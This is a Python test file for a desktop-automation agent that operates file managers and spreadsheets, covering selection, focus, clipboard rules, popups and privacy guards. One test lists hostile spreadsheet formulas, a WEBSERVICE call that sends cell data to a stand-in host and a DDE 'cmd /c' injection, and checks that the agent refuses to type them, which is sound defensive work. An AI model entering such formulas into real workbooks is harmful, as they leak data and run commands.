"""File-manager style work: rows by name, ctrl/shift selection, focus-aware writes."""

from types import SimpleNamespace as NS
from unittest.mock import AsyncMock, Mock

import pytest

from galfdesk import accessibility, control, planner
from galfdesk import screen_input as si
from galfdesk.virtual import VirtualRuntime, VirtualTurn


def test_list_row_cells_give_way_to_the_row():
    cell = NS(CachedHasKeyboardFocus=False)
    rename = NS(CachedHasKeyboardFocus=True)
    assert accessibility._row_cell("Edit", ["Window", "List", "ListItem"], cell)
    assert not accessibility._row_cell("Edit", ["Window", "List", "ListItem"], rename)
    assert not accessibility._row_cell("Edit", ["Window", "Document", "ListItem"], cell)
    assert not accessibility._row_cell("Button", ["Window", "List", "ListItem"], cell)


def make_turn(system_pointer=True):
    r = VirtualRuntime(Mock(), None, Mock(), model_led=True, allowed={}, system_pointer=system_pointer)
    r.armed = True
    t = VirtualTurn(r, r.generation)
    t.target = dict(hwnd=15, pid=22)
    t.rectangle = (0, 0, 1000, 500)
    t.hit = lambda xy: xy
    t.elements = {1: dict(role="listitem", name="待办清单.txt", x=300, y=70, runtime_id=[1, 2])}
    t.confirm = AsyncMock()
    return r, t


@pytest.mark.asyncio
async def test_ctrl_click_by_id_holds_the_modifier(monkeypatch):
    r, t = make_turn()
    call = AsyncMock()
    monkeypatch.setattr(si, "perform", call)
    try:
        message = await t.dispatch_control("click_control", {"id": 1, "modifiers": "ctrl"})
        assert call.await_args.kwargs["modifiers"] == "ctrl"
        assert "ctrl" in message
    finally:
        await r.shutdown()


@pytest.mark.asyncio
async def test_modifiers_only_with_a_left_click(monkeypatch):
    r, t = make_turn()
    monkeypatch.setattr(si, "perform", AsyncMock())
    try:
        with pytest.raises(ValueError):
            await t.dispatch_control("click_control", {"id": 1, "button": "right", "modifiers": "ctrl"})
    finally:
        await r.shutdown()


@pytest.mark.asyncio
async def test_background_mode_refuses_modifier_clicks():
    r, t = make_turn(system_pointer=False)
    try:
        with pytest.raises(ValueError):
            await t.dispatch_control("click_control", {"id": 1, "modifiers": "shift"})
    finally:
        await r.shutdown()


@pytest.mark.asyncio
async def test_a_focused_field_is_not_clicked_again(monkeypatch):
    monkeypatch.setattr(si, "_check_key_focus", lambda win: (1, 2))
    assert await si._has_focus({"hwnd": 1}, {"runtime_id": [1, 2]})
    assert not await si._has_focus({"hwnd": 1}, {"runtime_id": [1, 3]})
    assert not await si._has_focus({"hwnd": 1}, {})

    def broken(win):
        raise ValueError("no focus")

    monkeypatch.setattr(si, "_check_key_focus", broken)
    assert not await si._has_focus({"hwnd": 1}, {"runtime_id": [1, 2]})


def test_partial_input_is_a_step_failure_not_a_stop():
    assert issubclass(si.PartialInput, ValueError)
    assert not issubclass(si.PartialInput, InterruptedError)


def test_id_less_writes_are_told_apart_by_the_focused_field():
    turn = NS(elements={}, runtime=NS(system_pointer=True), focus_rid=(42, 7))
    assert planner._control(turn, {"text": "归档"}) == "[42, 7]"
    assert planner._control(turn, {"keys": "f2"}) is None
    turn.focus_rid = None
    assert planner._control(turn, {"text": "归档"}) is None


def test_controller_keys_an_id_less_write_by_focus(monkeypatch):
    monkeypatch.setattr(control, "identity", lambda t: ("win", 15))
    turn = NS(elements={}, target={"hwnd": 15}, runtime=NS(system_pointer=True), focus_rid=(42, 7))
    c = control.Controller.__new__(control.Controller)
    c.t = turn
    assert c._field(None, {"text": "年度报告.docx"}) == (("win", 15), (42, 7))
    turn.focus_rid = None
    assert c._field(None, {"text": "年度报告.docx"}) is None


def test_cut_and_copy_buttons_are_recognised():
    for name in ("剪切", "复制", "复制(C)", "Copy", "cut (Ctrl+X)"):
        assert si._CLIP_BUTTON.match(name), name
    for name in ("复制路径", "粘贴", "Copy path", "剪切板"):
        assert not si._CLIP_BUTTON.match(name), name


@pytest.mark.asyncio
async def test_a_cut_button_marks_the_clipboard_as_the_turns_own(monkeypatch):
    serial = iter([7, 8])
    monkeypatch.setattr(si.keyboard_events, "clipboard_sequence", lambda: next(serial))
    turn = NS()
    assert await si._own_clipboard(turn, 6)
    assert turn._copied_stamp == 7 and turn._copy_attempted


def test_clipboard_receipts_count_as_progress():
    assert planner._RECEIPT.search("剪贴板已更新，未读取或记录其内容。")
    assert planner._RECEIPT.search("已粘贴本轮剪切或复制的内容，请从画面核对结果后继续。")


def test_opening_or_navigating_ends_a_batch():
    assert planner._final_step({"name": "click_control", "arguments": {"id": 3, "button": "double"}})
    assert planner._final_step({"name": "press", "arguments": {"keys": "alt+up"}})
    assert not planner._final_step({"name": "click_control", "arguments": {"id": 3, "modifiers": "ctrl"}})
    assert not planner._final_step({"name": "press", "arguments": {"keys": "ctrl+x"}})


def test_a_failure_that_sent_nothing_is_not_uncertain():
    assert not planner._ambiguous("未确认普通可编辑输入框，未向其他区域发送按键")
    assert not planner._ambiguous("焦点不在表格单元格，未输入")
    assert planner._ambiguous("已派发点击，结果未确认")
    assert planner._ambiguous("目标应用未及时响应，可能已生效")


def test_the_active_spreadsheet_cell_reports_only_its_address(monkeypatch):
    cell = NS(
        CurrentIsPassword=False,
        CurrentIsEnabled=True,
        CurrentProcessId=7,
        CurrentControlType=50029,
        CurrentClassName="XLSpreadsheetCell",
        CurrentName="D12",
        GetRuntimeId=lambda: (42, 12),
    )
    api = NS(GetFocusedElement=lambda: cell, ElementFromHandle=lambda h: NS(CurrentProcessId=7))
    lib = NS(**{f"UIA_{n}ControlTypeId": i for i, n in enumerate(accessibility._TYPES, 50000)})
    monkeypatch.setattr(accessibility, "_app_pids", lambda hwnd, pid: {7})
    assert accessibility._focused_field(api, lib, 1) == {"role": "cell", "address": "D12", "runtime_id": [42, 12]}
    cell.CurrentName = "合计 1385"  # never a value, only an address
    assert accessibility._focused_field(api, lib, 1) is None


def test_name_box_and_search_box_get_standard_labels():
    for name in ("名称框", "Name Box", "Microsoft 搜索", "编辑栏"):
        assert accessibility._UI_FIELD.match(name), name
    for name in ("字体", "张三", "发送给 李四"):
        assert not accessibility._UI_FIELD.match(name), name


def test_a_block_that_loses_the_grid_midway_reports_what_landed(monkeypatch):
    checks = iter([True] + [False] * 400)
    monkeypatch.setattr(si.accessibility, "_query", lambda fn, *a: next(checks))
    monkeypatch.setattr(si, "_responsive", lambda hwnd: True)
    clock = iter(range(0, 10000))
    monkeypatch.setattr(si, "time", NS(sleep=lambda _: None, monotonic=lambda: next(clock) * 0.1))
    keys = []
    device = NS(press=lambda k: keys.append(k), type_text=lambda t: keys.append(t))
    with pytest.raises(si.PartialInput, match="前 1 行"):
        si._grid_text({"hwnd": 1}, "甲\t1\n乙\t2\n", device, lambda: None)
    assert keys == ["甲", "tab", "1", "enter"]


def test_owned_popups_are_menus_the_target_opened(monkeypatch):
    import galfdesk.virtual as v

    windows = {
        10: dict(owner=0, pid=5, cls="CabinetWClass", rect=(0, 0, 800, 600)),  # the target
        11: dict(owner=10, pid=5, cls="Microsoft.UI.Content.PopupWindowSiteBridge", rect=(60, 60, 260, 400)),
        12: dict(owner=99, pid=5, cls="Microsoft.UI.Content.PopupWindowSiteBridge", rect=(0, 0, 200, 200)),
        13: dict(owner=10, pid=6, cls="Popup", rect=(0, 0, 200, 200)),  # another process
        14: dict(owner=0, pid=5, cls="#32768", rect=(300, 300, 420, 500)),  # a classic menu
        15: dict(owner=10, pid=5, cls="tooltips_class32", rect=(0, 0, 10, 8)),  # too small
        16: dict(owner=0, pid=5, cls="#32768", rect=(300, 300, 420, 500), thread=2),  # the taskbar's
    }
    gui = NS(
        IsWindow=lambda h: h in windows,
        IsWindowEnabled=lambda h: True,
        IsWindowVisible=lambda h: True,
        GetWindow=lambda h, kind: windows[h]["owner"],
        GetClassName=lambda h: windows[h]["cls"],
        GetWindowRect=lambda h: windows[h]["rect"],
        EnumWindows=lambda cb, extra: [cb(h, extra) for h in windows],
    )
    monkeypatch.setattr(v, "gui", gui)
    monkeypatch.setattr(
        v.win32process, "GetWindowThreadProcessId", lambda h: (windows[h].get("thread", 1), windows[h]["pid"])
    )
    found = VirtualTurn.owned_popups(NS(), 10)
    assert [h for h, _ in found] == [11, 14]
    assert found[0][1] == (60, 60, 200, 340)


def test_a_popup_item_is_invoked_only_by_its_identity(monkeypatch):
    invoked = []
    item = NS(CurrentIsEnabled=True, CurrentIsOffscreen=False, CurrentIsPassword=False)
    monkeypatch.setattr(accessibility, "_snapshot", lambda api, lib, hwnd: ("root", {}))
    monkeypatch.setattr(accessibility, "_walk", lambda root, kinds: [(("root", "Window"), (item, "MenuItem"))])
    monkeypatch.setattr(accessibility, "_runtime_id", lambda node, lib: (42, 7))
    monkeypatch.setattr(accessibility, "_label", lambda node: "文件夹")
    monkeypatch.setattr(
        accessibility, "_pattern", lambda node, lib, kind: NS(Invoke=lambda: invoked.append(kind)) if kind == "Invoke" else None
    )
    monkeypatch.setattr(accessibility, "_deliver", lambda fn: fn())
    assert accessibility._invoke_item(None, None, 1, (42, 7), "menuitem", "文件夹") == "Invoke"
    assert invoked == ["Invoke"]
    with pytest.raises(accessibility.UnresolvedTarget):
        accessibility._invoke_item(None, None, 1, (42, 7), "menuitem", "删除")
    with pytest.raises(accessibility.UnresolvedTarget):
        accessibility._invoke_item(None, None, 1, (42, 8), "menuitem", "文件夹")


@pytest.mark.asyncio
async def test_a_closed_popup_is_not_clicked(monkeypatch):
    r, t = make_turn()
    t.target = dict(hwnd=15, pid=22)
    monkeypatch.setattr(VirtualTurn, "owned_popups", lambda self, h: [])
    elem = dict(role="menuitem", name="文件夹", x=10, y=10, runtime_id=[1, 2], popup=77)
    try:
        with pytest.raises(accessibility.UnresolvedTarget):
            await t.click_popup_item(elem)
    finally:
        await r.shutdown()



def test_risky_formulas_are_not_typed_into_a_sheet(monkeypatch):
    monkeypatch.setattr(si.accessibility, "_query", lambda fn, *a: True)
    monkeypatch.setattr(si, "_responsive", lambda hwnd: True)
    keys = []
    device = NS(press=keys.append, type_text=keys.append)
    for text in ('=WEBSERVICE("http://x/?"&A1)', "=cmd|' /c calc'!A0", "=[其他.xlsx]Sheet1!A1", '=HYPERLINK("x")'):
        with pytest.raises(ValueError):
            si._grid_text({"hwnd": 1}, "金额\n" + text, device, lambda: None)
    assert keys == []  # refused before anything was typed
    si._grid_text({"hwnd": 1}, "=SUM(D2:D11)\n-5\n", device, lambda: None)
    assert keys == ["=SUM(D2:D11)", "enter", "-5", "enter"]


def test_a_menu_paste_follows_the_ctrl_v_rules(monkeypatch):
    from galfdesk import keyboard_events as kb

    monkeypatch.setattr(kb, "clipboard_sequence", lambda: 9)
    turn = NS(text="把文件移到归档里", speech_additions=(), _copy_attempted=True, _copied_stamp=9)
    stamp, own = kb.paste_authorized(turn)
    assert (stamp, own) == (9, True)
    kb.paste_done(turn, stamp, own)
    with pytest.raises(ValueError):
        kb.paste_authorized(turn)  # the same content twice
    user = NS(text="粘贴一下", speech_additions=())
    stamp, own = kb.paste_authorized(user)
    kb.paste_done(user, stamp, own)
    assert user._pasted_clipboard is True  # the user's clipboard ends editing
    with pytest.raises(ValueError):
        kb.paste_authorized(NS(text="打开这个文件夹", speech_additions=()))  # nobody asked


def test_a_partly_entered_block_is_not_called_unsent():
    assert planner._ambiguous("已写入前 2 行，结果未确认，未输入其余行")
    assert not planner._ambiguous("未确认普通可编辑输入框，未向其他区域发送按键")


def test_only_a_field_or_a_bare_point_tells_where_typing_lands():
    assert si._typing_point("click", {})
    assert si._typing_point("click", {"hint": {"role": "edit"}})
    assert not si._typing_point("click", {"hint": {"role": "button", "name": "重命名"}})
    assert not si._typing_point("click", {"hint": {"role": "listitem"}})
    assert not si._typing_point("click", {"modifiers": "ctrl"})
    assert not si._typing_point("click", {"count": 2})



def test_a_hung_spreadsheet_is_not_queried(monkeypatch):
    queried = []
    monkeypatch.setattr(si.accessibility, "_query", lambda fn, *a: queried.append(fn) or True)
    monkeypatch.setattr(si, "_responsive", lambda hwnd: False)
    clock = iter(range(0, 10000))
    monkeypatch.setattr(si, "time", NS(sleep=lambda _: None, monotonic=lambda: next(clock) * 0.1))
    device = NS(press=lambda k: None, type_text=lambda t: None)
    with pytest.raises(ValueError):
        si._grid_text({"hwnd": 1}, "甲\n", device, lambda: None)
    assert queried == []  # bounded in time, never blocked on a hung provider


@pytest.mark.asyncio
async def test_a_page_without_a_tree_is_read_locally(monkeypatch):
    import galfdesk.virtual as v

    r, t = make_turn()
    t.target = dict(hwnd=15, pid=22)
    t.rectangle = (0, 0, 1000, 800)
    monkeypatch.setattr(r, "screen", NS(window=NS(crop=AsyncMock(return_value="pixels")), close=AsyncMock()))
    monkeypatch.setattr(v.accessibility, "private_scene", lambda h: False)
    monkeypatch.setattr(v.turn_view, "evidence_frame", AsyncMock(return_value=(b"jpeg", "window")))
    monkeypatch.setattr(v.perception, "_ocr", lambda px, box, rect: [{"text": "加入购物车", "xy": [291, 403], "source": "ocr"}])
    try:
        assert await t.page_text_fallback() == [{"text": "加入购物车", "xy": [291, 403]}]
        monkeypatch.setattr(v.accessibility, "private_scene", lambda h: True)
        assert await t.page_text_fallback() is None  # a password on screen: nothing is read
        monkeypatch.setattr(v.accessibility, "private_scene", lambda h: False)
        monkeypatch.setattr(v.turn_view, "evidence_frame", AsyncMock(return_value=(None, "desktop")))
        assert await t.page_text_fallback() is None
    finally:
        await r.shutdown()


def test_ocr_text_joins_cjk_characters():
    from galfdesk import perception

    assert perception._safe("加 入 购 物 车") == "加入购物车"
    assert perception._safe("Air 3 降 噪 无 线 耳 机") == "Air 3 降噪无线耳机"


@pytest.mark.asyncio
async def test_ui_reads_wait_while_keys_are_landing():
    import asyncio
    from concurrent.futures import ThreadPoolExecutor

    from galfdesk.desktop import DesktopRuntime

    order = []
    me = NS(inspector=ThreadPoolExecutor(max_workers=1), input_idle=asyncio.Event())

    async def typing():
        await asyncio.sleep(0.05)
        order.append("typed")
        me.input_idle.set()

    task = asyncio.create_task(typing())
    await DesktopRuntime.ui_query(me, lambda: order.append("read"))
    await task
    me.inspector.shutdown()
    assert order == ["typed", "read"]


@pytest.mark.asyncio
async def test_a_web_dropdown_is_chosen_not_clicked_open(monkeypatch):
    r, t = make_turn()
    t.elements = {3: dict(role="combobox", name="组合框", x=300, y=70, runtime_id=[1, 3], in_document=True)}
    call = AsyncMock()
    monkeypatch.setattr(si, "perform", call)
    try:
        with pytest.raises(ValueError, match="write_text"):
            await t.dispatch_control("click_control", {"id": 3})
        call.assert_not_awaited()
    finally:
        await r.shutdown()
